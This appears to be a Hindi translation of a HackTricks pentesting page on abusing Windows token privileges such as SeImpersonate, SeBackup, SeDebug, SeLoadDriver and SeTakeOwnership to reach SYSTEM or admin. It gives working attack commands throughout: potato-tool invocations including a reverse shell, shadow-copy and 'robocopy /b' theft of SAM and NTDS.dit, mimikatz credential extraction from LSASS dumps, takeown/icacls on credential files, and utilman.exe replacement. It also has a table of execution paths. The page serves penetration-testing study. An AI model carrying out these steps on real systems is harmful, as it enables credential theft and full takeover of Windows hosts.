# <span class="translation-source-anchor" id="abusing-tokens"></span>टोकन का दुरुपयोग

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>टोकन

अगर आप **नहीं जानते कि Windows Access Tokens क्या हैं** , तो आगे बढ़ने से पहले यह पेज पढ़ें:


{{#ref}}
access-tokens.md
{{#endref}}

**आपके पास पहले से मौजूद टोकनों का दुरुपयोग करके विशेषाधिकार बढ़ाना संभव हो सकता है।**

### SeImpersonatePrivilege

यह विशेषाधिकार किसी प्रक्रिया को उस टोकन का हैंडल मिलने पर उसकी नकल करने की अनुमति देता है (लेकिन टोकन बनाने की नहीं)। किसी Windows सेवा (DCOM) को किसी exploit के विरुद्ध NTLM प्रमाणीकरण करने के लिए प्रेरित करके उससे विशेषाधिकार-युक्त टोकन प्राप्त किया जा सकता है, जिससे आगे SYSTEM विशेषाधिकारों के साथ प्रक्रिया चलाना संभव हो जाता है।<sup>[[2]](#references)</sup> इस तरीके का उपयोग [JuicyPotato](https://github.com/ohpe/juicy-potato) जैसे टूल से किया जा सकता है, [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (जिसके लिए WinRM अक्षम होना आवश्यक है), [SweetPotato](https://github.com/CCob/SweetPotato), और [PrintSpoofer](https://github.com/itm4n/PrintSpoofer)।

केवल loopback पर उपलब्ध वेब एप्लिकेशन भी एक अलग coercion संकेत हो सकता है, यदि कोई स्थानीय उपयोगकर्ता ऐसे प्रमाणीकृत endpoint तक पहुँच सकता है जो अधिक विशेषाधिकार-युक्त पहचान के अंतर्गत caller द्वारा चुने गए URL पर अनुरोध करता हो। endpoint के प्राधिकरण और URL प्रतिबंधों, वास्तविक outbound client की पहचान और प्रमाणीकरण व्यवहार, तथा इस बात की समीक्षा करें कि क्या वह client कम विशेषाधिकार-युक्त उपयोगकर्ता द्वारा नियंत्रित listener तक पहुँच सकता है। सिर्फ़ सक्षम `SeImpersonatePrivilege`, IIS listener, या URL-fetch पैरामीटर से विशेषाधिकार-युक्त टोकन या विशेषाधिकार-वृद्धि का रास्ता साबित नहीं होता। इस समीक्षा को निष्क्रिय रखें; enumeration के दौरान coercion अनुरोध न भेजें। Microsoft के [client impersonation](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) और [IIS application-pool identity](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) दस्तावेज़ देखें।

आधुनिक ऑपरेटर नोट्स:

- **JuicyPotato पुराना हो चुका है**: Windows 10 1809+/Server 2019+ पर, जो RPC/COM सतह अब भी पहुँच में हो उसके अनुसार **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, या **PrintSpoofer** को प्राथमिकता दें।
- यदि आपने **`LOCAL SERVICE`** या **`NETWORK SERVICE`** के रूप में चल रही सेवा से समझौता किया है और `whoami /priv` में `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` के बिना **फ़िल्टर किया हुआ टोकन** दिखता है, तो पहले खाते का **डिफ़ॉल्ट विशेषाधिकार सेट** बहाल करें (उदाहरण के लिए **FullPowers** का उपयोग करके), फिर बाद में potato परिवार के टूल दोबारा आज़माएँ।<sup>[[3]](#references)</sup>
- कुछ नए forks मूल टूल की तुलना में ऑपरेटर के लिए अधिक सुविधाजनक हैं। उदाहरण के लिए, **SigmaPotato** reflection/in-memory execution और आधुनिक Windows संगतता जोड़ता है, जबकि **PrintNotifyPotato** PrintNotify COM सेवा का दुरुपयोग करता है और पारंपरिक Spooler पथ अक्षम होने पर अक्सर उपयोगी होता है।

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

यह **SeImpersonatePrivilege** से काफ़ी मिलता-जुलता है; विशेषाधिकार-युक्त टोकन पाने के लिए यह **वही तरीका** इस्तेमाल करेगा।\
इसके बाद, यह विशेषाधिकार किसी नई/निलंबित प्रक्रिया को **प्राथमिक टोकन असाइन करने** की अनुमति देता है। विशेषाधिकार-युक्त प्रतिरूपण टोकन से आप एक प्राथमिक टोकन (DuplicateTokenEx) बना सकते हैं।\
इस टोकन से, आप 'CreateProcessAsUser' का उपयोग करके एक **नई प्रक्रिया** बना सकते हैं, या किसी प्रक्रिया को निलंबित अवस्था में बनाकर **टोकन सेट** कर सकते हैं (सामान्यतः, आप चल रही प्रक्रिया के प्राथमिक टोकन को संशोधित नहीं कर सकते)।<sup>[[2]](#references)</sup>

### SeTcbPrivilege

यदि आपने यह टोकन सक्षम किया है, तो आप क्रेडेंशियल जाने बिना किसी भी अन्य उपयोगकर्ता के लिए **KERB_S4U_LOGON** का उपयोग करके **प्रतिरूपण टोकन** प्राप्त कर सकते हैं, टोकन में **कोई भी समूह** (admins) जोड़ सकते हैं, टोकन का **अखंडता स्तर** "**मध्यम**" पर सेट कर सकते हैं, और यह टोकन **वर्तमान थ्रेड** को असाइन कर सकते हैं (SetThreadToken)।<sup>[[2]](#references)</sup>

### SeBackupPrivilege

इस विशेषाधिकार के कारण सिस्टम किसी भी फ़ाइल के लिए **सभी पढ़ने की पहुँच प्रदान** करता है (यह केवल पढ़ने की कार्रवाइयों तक सीमित है)। इसका उपयोग रजिस्ट्री से स्थानीय Administrator खातों के **पासवर्ड हैश पढ़ने** के लिए किया जाता है, जिसके बाद हैश के साथ "**psexec**" या "**wmiexec**" जैसे टूल इस्तेमाल किए जा सकते हैं (Pass-the-Hash तकनीक)। हालाँकि, यह तकनीक दो स्थितियों में विफल हो जाती है: जब Local Administrator खाता अक्षम हो, या जब कोई नीति दूरस्थ रूप से कनेक्ट होने वाले Local Administrators के प्रशासनिक अधिकार हटा देती हो।<sup>[[2]](#references)</sup>\
व्यवहार में, सबसे भरोसेमंद अंतर्निर्मित कार्यप्रवाह आम तौर पर **VSS + `robocopy /b`** होता है: एक शैडो कॉपी बनाएँ/उसे उपलब्ध कराएँ, फिर **बैकअप मोड** में `SAM`/`SYSTEM` या `NTDS.dit` कॉपी करें, जिससे फ़ाइल ACL बायपास हो जाते हैं।<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

आप इस विशेषाधिकार का **दुरुपयोग** इन तरीकों से कर सकते हैं:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec) में **IppSec** को फ़ॉलो करके
- या इसके अनुभाग **Backup Operators के साथ विशेषाधिकार बढ़ाना** में बताए अनुसार:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

यह विशेषाधिकार किसी भी सिस्टम फ़ाइल पर **लिखने की पहुँच** देता है, फ़ाइल की पहुँच नियंत्रण सूची (ACL) चाहे जो भी हो। यह विशेषाधिकार विशेषाधिकार बढ़ाने की कई संभावनाएँ खोलता है, जिनमें **सेवाओं को संशोधित करना**, DLL Hijacking करना और Image File Execution Options के ज़रिए **डीबगर** सेट करना जैसी अन्य तकनीकें शामिल हैं।<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege एक शक्तिशाली अनुमति है, जो विशेष रूप से तब उपयोगी है जब किसी उपयोगकर्ता के पास टोकन का प्रतिरूपण करने की क्षमता हो, लेकिन SeImpersonatePrivilege न होने पर भी उपयोगी है। यह क्षमता ऐसे टोकन का प्रतिरूपण करने की योग्यता पर निर्भर करती है जो उसी उपयोगकर्ता का प्रतिनिधित्व करता हो और जिसका अखंडता स्तर वर्तमान प्रक्रिया के अखंडता स्तर से अधिक न हो।<sup>[[2]](#references)</sup>

**मुख्य बातें:**

- **SeImpersonatePrivilege के बिना प्रतिरूपण:** विशिष्ट शर्तों के तहत टोकन का प्रतिरूपण करके EoP के लिए SeCreateTokenPrivilege का उपयोग करना संभव है।
- **टोकन प्रतिरूपण की शर्तें:** सफल प्रतिरूपण के लिए ज़रूरी है कि लक्ष्य टोकन उसी उपयोगकर्ता का हो और उसका अखंडता स्तर, प्रतिरूपण करने वाली प्रक्रिया के अखंडता स्तर के बराबर या उससे कम हो।
- **प्रतिरूपण टोकन बनाना और संशोधित करना:** उपयोगकर्ता एक प्रतिरूपण टोकन बना सकते हैं और उसमें किसी विशेषाधिकार-प्राप्त समूह का SID (सुरक्षा पहचानकर्ता) जोड़कर उसे अधिक सक्षम बना सकते हैं।

### SeLoadDriverPrivilege

यह विशेषाधिकार किसी प्रक्रिया को विशिष्ट `ImagePath` और `Type` मानों वाली रजिस्ट्री प्रविष्टि बनाकर **डिवाइस ड्राइवर लोड और अनलोड** करने की अनुमति देता है। चूँकि `HKLM` (HKEY_LOCAL_MACHINE) तक सीधे लिखने की पहुँच प्रतिबंधित है, इसलिए इसके बजाय `HKCU` (HKEY_CURRENT_USER) का उपयोग किया जा सकता है। हालाँकि, `HKCU` प्रविष्टि को कर्नेल द्वारा ड्राइवर कॉन्फ़िगरेशन के रूप में पहचाने जाने योग्य बनाने के लिए एक विशिष्ट पथ आवश्यक है।<sup>[[2]](#references)</sup>

आधुनिक समय में इसका आक्रामक उपयोग आमतौर पर **BYOVD** (अपना स्वयं का असुरक्षित ड्राइवर लाएँ) होता है: **हस्ताक्षरित लेकिन असुरक्षित** कर्नेल ड्राइवर लोड करें और फिर सुरक्षा निष्क्रिय करने या कर्नेल कोड निष्पादन तक पहुँचने के लिए उसके IOCTL का उपयोग करें। ध्यान रखें कि हाल के Windows 11/Server बिल्ड में **Microsoft की असुरक्षित ड्राइवर ब्लॉकलिस्ट** और/या **HVCI/Memory Integrity** अक्सर पुराने सार्वजनिक चेन को काम नहीं करने देते, इसलिए `szkg64.sys`-शैली के पारंपरिक उदाहरण अब हर स्थिति में भरोसेमंद नहीं हैं।

यह पथ `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` है, जहाँ `<RID>` मौजूदा उपयोगकर्ता का Relative Identifier है। `HKCU` के अंदर यह पूरा पथ बनाया जाना चाहिए और दो मान सेट किए जाने चाहिए:<sup>[[2]](#references)</sup>

- `ImagePath`, जो निष्पादित की जाने वाली बाइनरी का पथ है
- `Type`, जिसका मान `SERVICE_KERNEL_DRIVER` (`0x00000001`) है।

**अनुसरण करने के चरण:**

1. लिखने की पहुँच प्रतिबंधित होने के कारण `HKLM` के बजाय `HKCU` का उपयोग करें।
2. `HKCU` के भीतर पथ `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` बनाएँ, जहाँ `<RID>` मौजूदा उपयोगकर्ता के Relative Identifier को दर्शाता है।
3. `ImagePath` को बाइनरी के निष्पादन पथ पर सेट करें।
4. `Type` को `SERVICE_KERNEL_DRIVER` (`0x00000001`) पर सेट करें।

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

इस विशेषाधिकार का दुरुपयोग करने के और तरीके [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege) में

### SeTakeOwnershipPrivilege

यह **SeRestorePrivilege** के समान है। इसका मुख्य कार्य किसी प्रक्रिया को **किसी ऑब्जेक्ट का स्वामित्व लेने** की अनुमति देना है, जिससे WRITE_OWNER पहुँच अधिकार देकर स्पष्ट विवेकाधीन पहुँच की आवश्यकता को दरकिनार किया जा सकता है। इस प्रक्रिया में पहले लेखन के उद्देश्य से इच्छित रजिस्ट्री कुंजी का स्वामित्व हासिल किया जाता है, फिर लेखन की अनुमति देने के लिए DACL बदली जाती है।<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

यह विशेषाधिकार **अन्य प्रक्रियाओं को डीबग करने** की अनुमति देता है, जिसमें उनकी मेमोरी पढ़ना और लिखना भी शामिल है। इस विशेषाधिकार के साथ मेमोरी इंजेक्शन की कई रणनीतियाँ अपनाई जा सकती हैं, जो अधिकांश एंटीवायरस और होस्ट इंट्रूज़न प्रिवेंशन समाधानों से बच निकलने में सक्षम हैं।<sup>[[2]](#references)</sup>

आधुनिक Windows में याद रखें कि `SeDebugPrivilege` आमतौर पर **गैर-संरक्षित SYSTEM प्रक्रियाओं** को खोलने और उनके टोकन की प्रतिलिपि बनाने के लिए पर्याप्त है, लेकिन इससे यह **गारंटी नहीं** मिलती कि आप **LSASS** तक पहुँच पाएँगे। यदि **RunAsPPL / LSA Protection** सक्षम है, तो `SeDebugPrivilege` मौजूद होने पर भी गैर-संरक्षित प्रक्रियाएँ LSASS को पढ़ नहीं सकतीं और न ही उसमें इंजेक्शन कर सकती हैं। ऐसी स्थिति में किसी अन्य गैर-PPL SYSTEM प्रक्रिया से टोकन चुराएँ, या यह मानने के बजाय कि `procdump` काम करेगा, PPL बायपास/BYOVD के साथ चेन बनाएँ। `SeDebugPrivilege` + `SeImpersonatePrivilege` का उपयोग करके टोकन की पूरी प्रतिलिपि बनाने का उदाहरण देखने के लिए [यह पृष्ठ](sedebug-+-seimpersonate-copy-token.md) देखें।

#### <span class="translation-source-anchor" id="dump-memory"></span>मेमोरी डंप करें

किसी प्रक्रिया की **मेमोरी कैप्चर करने** के लिए [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) से [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) का उपयोग किया जा सकता है। विशेष रूप से, यह **लोकल सिक्योरिटी अथॉरिटी सबसिस्टम सर्विस (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** प्रक्रिया पर लागू हो सकता है, जो किसी उपयोगकर्ता के सिस्टम में सफलतापूर्वक लॉग इन करने के बाद उसके क्रेडेंशियल संग्रहीत करने के लिए ज़िम्मेदार होती है।

इसके बाद आप पासवर्ड प्राप्त करने के लिए इस डंप को mimikatz में लोड कर सकते हैं:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

पहले से सहेजा गया, पढ़ने योग्य LSASS डंप उपलब्ध हो सकता है, भले ही मौजूदा खाते को लाइव संरक्षित प्रक्रिया का कैप्चर लेने की अनुमति न हो। डंप फ़ाइल या इसी तरह के नाम वाले संग्रह को केवल एक सुराग मानें: पहुँच और सामग्री की पुष्टि करें, फिर जाँचें कि बरामद किया गया कोई क्रेडेंशियल अब भी वैध है और उच्चतर विशेषाधिकार वाला संदर्भ प्रदान करता है या नहीं। केवल फ़ाइल नामों से यह साबित नहीं होता कि किसी संग्रह में डंप है या उसमें मौजूद क्रेडेंशियल दोबारा इस्तेमाल किए जा सकते हैं।

#### RCE

यदि आप `NT SYSTEM` शेल प्राप्त करना चाहते हैं, तो आप यह इस्तेमाल कर सकते हैं:

- [**SeDebugPrivilege-Exploit (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (पावरशेल स्क्रिप्ट)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

यह अधिकार (वॉल्यूम रखरखाव कार्य करना) विशेषाधिकार-युक्त वॉल्यूम संचालन में सहायक हो सकता है, लेकिन अपने-आप पढ़ने योग्य रॉ-वॉल्यूम हैंडल या मनमानी फ़ाइलों तक पहुँच की गारंटी नहीं देता। डिवाइस ACL, टोकन की स्थिति, Windows का संस्करण और अनुरोधित कार्रवाई—ये सभी अब भी मायने रखते हैं। अनुमत वॉल्यूम-नियंत्रण कार्रवाई इसके बजाय फ़ाइल सिस्टम ACL बदल सकती है; यह बदलाव करने वाली और संभावित रूप से पूरे वॉल्यूम को प्रभावित करने वाली कार्रवाई है। CA होस्ट पर, प्रमाणपत्र का दुरुपयोग करने के लिए उपयोग योग्य निजी-कुंजी सामग्री तक पहुँच भी आवश्यक है, और EFS-संरक्षित फ़ाइलों के लिए अब भी अधिकृत डिक्रिप्शन या रिकवरी कुंजी चाहिए। विस्तृत पूर्वापेक्षाएँ नीचे देखें।<sup>[[5]](#references)</sup>

विस्तृत तकनीकें और शमन उपाय देखें:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>विशेषाधिकार जाँचें

```
whoami /priv
```

**Disabled के रूप में दिखाई देने वाले टोकन** को आम तौर पर सक्षम किया जा सकता है, इसलिए आप अक्सर _Enabled_ और _Disabled_ दोनों विशेषाधिकारों का दुरुपयोग कर सकते हैं।

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>सभी टोकन सक्षम करें

यदि आपके पास अक्षम विशेषाधिकार हैं, तो सभी टोकन सक्षम करने के लिए आप [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) स्क्रिप्ट का इस्तेमाल कर सकते हैं:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

या इस [**पोस्ट**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) में शामिल **स्क्रिप्ट** का।

## <span class="translation-source-anchor" id="table"></span>तालिका

टोकन विशेषाधिकारों की पूरी चीटशीट [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin) पर उपलब्ध है; नीचे दिए गए सारांश में केवल उन सीधे तरीकों की सूची होगी जिनसे विशेषाधिकार का दुरुपयोग करके एडमिन सत्र प्राप्त किया जा सकता है या संवेदनशील फ़ाइलें पढ़ी जा सकती हैं।<sup>[[1]](#references)</sup>

| विशेषाधिकार                  | प्रभाव      | टूल                    | निष्पादन पथ                                                                                                                                                                                                                                                                                                                                     | टिप्पणियाँ                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**एडमिन**_ | तृतीय-पक्ष टूल          | _"यह उपयोगकर्ता को टोकन का प्रतिरूपण करने और potato.exe, rottenpotato.exe तथा juicypotato.exe जैसे टूल का इस्तेमाल करके nt system तक विशेषाधिकार बढ़ाने की अनुमति देगा।"_                                                                                                                                                                                                      | अपडेट के लिए [Aurélien Chalot](https://twitter.com/Defte_) को धन्यवाद। मैं जल्द ही इसे किसी रेसिपी की तरह समझाने की कोशिश करूँगा।                                                                                                                                                                                         |
| **`SeBackup`**             | **खतरा**  | _**अंतर्निहित कमांड**_ | `robocopy /b` या SeBackup-सक्षम कॉपी हेल्पर का इस्तेमाल करके संवेदनशील फ़ाइलें पढ़ें।                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` और कभी-कभी `%WINDIR%\MEMORY.DMP` के लिए बढ़िया है।<br><br>- `robocopy` सुविधाजनक है, लेकिन लॉक की गई/खुली फ़ाइलों के लिए समर्पित SeBackup cmdlets/APIs अक्सर अधिक लचीले होते हैं।</p>                                                                                                   |
| **`SeCreateToken`**        | _**एडमिन**_ | तृतीय-पक्ष टूल          | `NtCreateToken` का उपयोग करके स्थानीय एडमिन अधिकारों सहित मनमाना टोकन बनाएँ।                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**एडमिन**_ | **PowerShell**          | किसी **non-PPL** SYSTEM टोकन की डुप्लिकेट बनाएँ या गैर-संरक्षित प्रक्रिया से मेमोरी डंप करें।                                                                                                                                                                                                                                                                 | <p>यदि RunAsPPL/LSA Protection सक्षम है, तो LSASS डंपिंग को आम तौर पर रोका जाता है।</p><p>स्क्रिप्ट यहाँ मिलेगी: [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**एडमिन**_ | तृतीय-पक्ष टूल          | SYSTEM शेल शुरू करने के लिए **Potato परिवार** / named-pipe प्रतिरूपण का उपयोग करें (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` आदि)।                                                                                                                                                                                    | <p>IIS APPPOOL, MSSQL, शेड्यूल किए गए टास्क जैसे सर्विस अकाउंट से, या ऐसे किसी भी संदर्भ से सबसे व्यावहारिक है जिसके पास पहले से `SeImpersonatePrivilege` है।</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**एडमिन**_ | तृतीय-पक्ष टूल          | <p>1. हस्ताक्षरित, लेकिन असुरक्षित कर्नेल ड्राइवर लोड करें (BYOVD)<br>2. कर्नेल में पढ़ने/लिखने की पहुँच पाने, सुरक्षा टूल अक्षम करने या SYSTEM तक विशेषाधिकार बढ़ाने के लिए ड्राइवर के IOCTL का उपयोग करें<br><br>वैकल्पिक रूप से, इस विशेषाधिकार का उपयोग <code>fltMC</code> के साथ सुरक्षा-संबंधी ड्राइवरों को अनलोड करने के लिए किया जा सकता है, यानी <code>fltMC sysmondrv</code></p>                     | <p>जैसे पुराने सार्वजनिक ड्राइवरों को <code>szkg64.sys</code> आधुनिक Windows में असुरक्षित-ड्राइवर ब्लॉकलिस्ट / HVCI द्वारा तेज़ी से ब्लॉक किया जा रहा है।</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**एडमिन**_ | **PowerShell**          | <p>1. SeRestore विशेषाधिकार मौजूद होने पर PowerShell/ISE लॉन्च करें।<br>2. <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a> के साथ विशेषाधिकार सक्षम करें)।<br>3. utilman.exe का नाम बदलकर utilman.old करें<br>4. cmd.exe का नाम बदलकर utilman.exe करें<br>5. कंसोल लॉक करें और Win+U दबाएँ</p> | <p>कुछ AV सॉफ़्टवेयर इस हमले का पता लगा सकते हैं।</p><p>वैकल्पिक तरीका इसी विशेषाधिकार का उपयोग करके "Program Files" में संग्रहीत सर्विस बाइनरी को बदलने पर निर्भर करता है</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**एडमिन**_ | _**अंतर्निहित कमांड**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe का नाम बदलकर utilman.exe करें<br>4. कंसोल लॉक करें और Win+U दबाएँ</p>                                                                                                                                       | <p>कुछ AV सॉफ़्टवेयर इस हमले का पता लगा सकते हैं।</p><p>वैकल्पिक तरीका इसी विशेषाधिकार का उपयोग करके "Program Files" में संग्रहीत सर्विस बाइनरी को बदलने पर निर्भर करता है।</p>                                                                                                                                                           |
| **`SeTcb`**                | _**एडमिन**_ | तृतीय-पक्ष टूल          | <p>टोकन में हेरफेर करके उनमें स्थानीय एडमिन अधिकार शामिल करें। इसके लिए SeImpersonate की आवश्यकता हो सकती है।</p><p>सत्यापन होना बाकी है।</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [gtworek/Priv2Admin - Windows विशेषाधिकारों से एडमिन तक पहुँचने के शोषण-पथ](https://github.com/gtworek/Priv2Admin)
- [2] [LPE के लिए टोकन विशेषाधिकारों का दुरुपयोग](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – मेरे विशेषाधिकार मुझे वापस दो! कृपया?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` बैकअप मोड फ़ाइल/फ़ोल्डर ACL जाँचों को बायपास करता है)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – वॉल्यूम रखरखाव कार्य करें (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA कुंजी निष्कर्षण → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
